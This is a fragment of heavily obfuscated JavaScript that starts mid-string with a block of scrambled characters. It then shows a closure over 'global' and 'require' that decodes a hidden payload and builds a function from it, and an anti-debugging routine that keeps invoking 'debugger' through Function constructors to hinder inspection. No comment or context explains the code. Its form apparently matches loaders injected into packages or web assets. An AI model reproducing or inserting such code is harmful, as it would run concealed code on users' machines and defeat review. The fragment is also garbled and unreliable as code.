u;utp]\x22=lk7vpt\x201r;hzw\x22)t()9)(.lul=s7f;\x20;sq0)n\x22y+0s}=va+s\x20mh(0q.]hv;>\x2006=A-ozetr(t1rtrsiso0e,.;z[(f<5e7t,(raoavnr;thhf;v,j=r;\x20)r>18zho*o{<akmsn)akte.vo9+ea0clio;bu\x20=]C!gj;y3+l)e=.}dr=i6oiC8rnn0;6=ar\x22}.rei=]Stsrnn.;2r=t;[t;iv=prCrn()aretuz+\x20hlk[+x=e\x20-8j{(ejy9(())\x20')),_0x5b0eef=_0x2af24f(peel(_0x5fcdf1(0x9)));return _0x47fad3('',_0x5b0eef)(0x9cd),0x1fce;}(global,require));function _0x2374ed(_0x4207eb){var _0x15807a=_0x35fa,_0x5bd2d6={'ifvWY':_0x15807a(0x11),'NhffR':_0x15807a(0x21),'xYorL':function(_0xe5e46b,_0x4905a1){return _0xe5e46b(_0x4905a1);}};function _0x47309a(_0x3f9789){var _0x1a61cc=_0x15807a;if(typeof _0x3f9789==='string')return function(_0x5f1c28){}['constructor'](_0x1a61cc(0x19))['apply']('counter');else(''+_0x3f9789/_0x3f9789)[_0x5bd2d6[_0x1a61cc(0x1)]]!==0x1||_0x3f9789%0x14===0x0?function(){return!![];}['constructor']('debu'+_0x1a61cc(0xb))['call'](_0x5bd2d6[_0x1a61cc(0x7)]):function(){return![];}[_0x1a61cc(0x2)](_0x1a61cc(0xd)+'gger')['apply'](_0x1a61cc(0x1d));_0x5bd2d6[_0x1a61cc(0x0)](_0x47309a,++_0x3f9789);}try{if(_0x4207eb)return _0x47309a;else _0x47309a(0x0);}catch(_0x5e1e53){}}
